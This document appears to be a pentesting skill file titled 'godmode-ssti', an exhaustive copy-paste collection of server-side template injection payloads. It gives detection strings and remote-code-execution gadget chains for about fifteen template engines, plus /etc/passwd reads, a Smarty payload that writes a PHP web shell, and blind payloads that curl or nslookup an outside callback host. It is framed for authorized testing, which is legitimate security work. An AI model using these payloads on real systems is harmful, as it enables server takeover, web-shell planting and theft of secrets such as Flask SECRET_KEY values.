# SSTI Payload Arsenal — `godmode-ssti`

Exhaustive, copy-paste payload set. Authorized testing only. **Detect → fingerprint → pick the engine's gadget.** Gadget chains are **version-pinned** — verify against the target build and prefer stable gadgets (`cycler`/`lipsum`/`request.application`) over brittle subclass-index ones. `SKILL.md` carries the curated subset and methodology. Prove with `id`/OAST/canary; gate anything that modifies the host.

Legend: `<id>` = your OAST subdomain.

---

## 1. Detection funnel

```text
${{<%[%'"}}%\          # errors if input reaches ANY parser (template or expression)
{{7*7}}               # 49 => Jinja2, Twig, Nunjucks, Jinjava (brace engines)
{{7*'7'}}             # 49 Jinja2/Nunjucks | 7777777 Twig    (splits the brace engines)
${7*7}                # 49 => Freemarker, Velocity(#set), Thymeleaf, JSP/Spring EL
#{7*7}                # 49 => Ruby slim / JSF EL
<%= 7*7 %>            # 49 => ERB (Ruby), EJS (Node)
@(7*7)                # 49 => Razor (.NET)
*{7*7}  ~{7*7}  #{...} // Thymeleaf expression types
{7*7}                 # Smarty (PHP) -> 49
a{*comment*}b         # Smarty comment proof
{{= 7*7}}  <%= 7*7 %> # EJS variants
```

CSTI vs SSTI: `{{7*7}}=49` in Angular/Vue is **client-side** (`godmode-xss`). Confirm server evaluation (response rendered without JS, or in an email/PDF).

## 2. Fingerprint deeper

```text
{{settings}} {{config}}                              # Jinja2/Flask config dump (SECRET_KEY)
{{7*'7'}}                                             # Jinja2 49 vs Twig 7777777
{{_self}} {{dump(app)}}                               # Twig/Symfony
${"freemarker.template.utility.Execute"?new()}        # Freemarker-only class
#set($x=1)$x                                          # Velocity directive
{$smarty.version}                                     # Smarty
${"".__class__}                                       # Mako (Python)
<%= `id` %>                                           # ERB
{{range.constructor("return global.process")()}}      # Nunjucks (Node)
#{7*7} / #{...}                                        # Pug interpolation
```

## 3. Jinja2 / Flask (Python) — RCE

```python
# recon
{{ config.items() }}                                  # Flask config incl. SECRET_KEY
{{ ''.__class__.__mro__[1].__subclasses__() }}        # subclass list (fragile — index shifts)
{{ request.application.__self__._get_data_for_json }} # object-graph recon
# stable RCE gadgets
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__.os.popen('id').read() }}
{{ joiner.__init__.__globals__.os.popen('id').read() }}
{{ namespace.__init__.__globals__.os.popen('id').read() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
{{ get_flashed_messages.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ url_for.__globals__.os.popen('id').read() }}
# write a file
{{ cycler.__init__.__globals__.os.popen('echo pwned>/tmp/gm-<id>.txt').read() }}
# read a file (no exec)
{{ ''.__class__.__mro__[1].__subclasses__()[?].('/etc/passwd').read() }}   # find file class by name
{{ (lipsum|attr('__globals__')).get('__builtins__').open('/etc/passwd').read() }}
```

### Jinja2 SandboxedEnvironment escapes (patched — report = upgrade)
```python
# CVE-2025-27516 (< 3.1.6): |attr reaches str.format which calls arbitrary methods
{{ ''|attr('format') }} ...                           # format-string gadget → method access
{{ (''|attr('__class__')|attr('__base__')) ... }}
# CVE-2024-56201 (< 3.1.5): control of BOTH template content AND filename → arbitrary Python
# |format / str.format_map based data disclosure of restricted attributes
```

## 4. Twig (PHP) — RCE

```php
{{ ['id']|filter('system') }}
{{ ['id']|map('system')|join }}
{{ ['id','']|reduce('system') }}
{{ _self.env.registerUndefinedFilterCallback("system") }}{{ _self.env.getFilter("id") }}
{{ _self.env.registerUndefinedFilterCallback("exec") }}{{ _self.env.getFilter("id") }}
{{ attribute(_self.env,"setCache",["ftp://attacker/"]) }} ...   # cache-poison route (older)
{{ "/etc/passwd"|file_excerpt(1,30) }}                          # file read (Symfony debug)
{{ include('/etc/passwd') }}
```

## 5. Freemarker (Java) — RCE

```java
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
${"freemarker.template.utility.Execute"?new()("id")}
<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>
${oc("java.lang.ProcessBuilder","id").start()}
${product.getClass().getProtectionDomain()...}                  # classloader recon
<#assign value="freemarker.template.utility.ObjectConstructor"?new()>
${value("java.lang.Runtime").getRuntime().exec("id")}
# TemplateModel/api bypass when Execute is removed:
${object?api.class.protectionDomain.codeSource ...}
```

## 6. Velocity (Java) — RCE

```java
#set($e="e")
$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id")
#set($str=$e.class.forName("java.lang.String"))
#set($rt=$e.class.forName("java.lang.Runtime"))
$rt.getRuntime().exec("id")
#set($p=$rt.getMethod("getRuntime",null).invoke(null,null).exec("id"))
$p.waitFor()
```

## 7. Thymeleaf + Spring EL (Java) — RCE

```java
${T(java.lang.Runtime).getRuntime().exec('id')}
__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x      # preprocessing (double underscore) — common route
*{T(java.lang.Runtime).getRuntime().exec('id')}
${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())}
# fragment-expression injection: th:fragment / templateName controlled by user
```

## 8. Pebble (Java) — RCE

```java
{% set cmd='id' %}
{{ beans.someBean }}
{{ (null|date).getClass().forName('java.lang.Runtime').getRuntime().exec('id') }}   # version-specific
{% raw %}...{% endraw %}
# newer Pebble: use the "SELECT"/"getRuntime" reflection chain via available objects — confirm first
```

## 9. Smarty (PHP) — RCE

```php
{system('id')}
{php}system('id');{/php}                                 # older Smarty with {php} enabled
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php system($_GET[0]); ?>",self::clearConfig())}
{$smarty.template_object->smarty->_compile_source(...)}  # compile-route (version-specific)
{function name='x'}{system('id')}{/function}
```

## 10. Mako (Python) — RCE

```python
${__import__('os').popen('id').read()}
<% import os %>${os.popen('id').read()}
<%! import os %>${os.system('id')}
${self.module.cache.util.os.system('id')}
```

## 11. ERB / Slim (Ruby) & EJS (Node)

```ruby
<%= `id` %>
<%= system('id') %>
<%= IO.popen('id').read %>
<%= Kernel.exec('id') %>
<%= eval('`id`') %>
```
```javascript
// EJS
<%= global.process.mainModule.require('child_process').execSync('id') %>
<%- global.process.mainModule.require('child_process').execSync('id') %>
// EJS CVE route (prototype-pollution-gated, < 3.1.7): poison options then render
// e.g. settings['view options'].client / outputFunctionName → code injection
```

## 12. Nunjucks (Node) — RCE

```javascript
{{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}
{{range.constructor("return global.process.mainModule.require('fs').readFileSync('/etc/passwd')")()}}
```

## 13. Handlebars (Node, logic-less) — gadget-dependent

```javascript
// no eval; needs a require/constructor gadget via runtime/helper. Classic chain:
{{#with "s" as |string|}}
  {{#with split as |conslist|}}
    {{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}
    {{#with string.split as |codelist|}}
      {{this.pop}}
      {{this.push "return global.process.mainModule.require('child_process').execSync('id');"}}
      {{this.pop}}
      {{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}
    {{/with}}
  {{/with}}
{{/with}}
// confirm available helpers/objects before relying on this; fixed in 4.7.10.
```

## 14. Jinjava (HubSpot, Java) — sandbox escapes (patched → report = upgrade)

```java
// CVE-2025-59340 (< 2.8.1): bypass sandbox to instantiate arbitrary Java classes → chain to RCE
// CVE-2026-25526 (2.8.0–2.8.2, fixed 2.8.3): bypass → arbitrary server file read
{{''.getClass().forName('java.lang.Runtime')...}}        // class reach via reflection
{{ request.getClass()... }}
// exact gadget is version-specific — read the CVE writeups and test against the build.
```

## 15. Razor (.NET), Go text/template, Groovy

```csharp
@(1+1)   @{ System.Diagnostics.Process.Start("cmd","/c id"); }    // Razor (needs compile context)
```
```go
{{.}} {{printf "%s" .}}                                            // Go text/template: data disclosure;
                                                                  // RCE only if methods/funcs exposed
```
```groovy
${"id".execute().text}                                            // Groovy GString/SimpleTemplateEngine
${Runtime.getRuntime().exec("id")}
```

## 16. Blind SSTI (OAST & timing)

```python
{{ cycler.__init__.__globals__.os.popen('curl http://<id>.oast.site').read() }}
{{ cycler.__init__.__globals__.os.popen('nslookup <id>.oast.site').read() }}
{{ cycler.__init__.__globals__.os.popen('sleep 10').read() }}      # timing fallback
```
```java
${"freemarker.template.utility.Execute"?new()("nslookup <id>.oast.site")}
```
```ruby
<%= `nslookup <id>.oast.site` %>
```
Unique subdomain per payload → attribute a delayed callback (queued email/PDF render) to the exact field.

## 17. Safe-PoC

- Confirm with `id`/`whoami`/`hostname` or a DNS callback — never destructive.
- Config read (`{{config}}` leaks `SECRET_KEY`) — redact; proving read access is enough.
- Write a timestamped canary `/tmp/gm-<id>.txt` to demonstrate write/exec.
- Capture request + engine fingerprint + command output + OS user. SSTI = full RCE for severity.
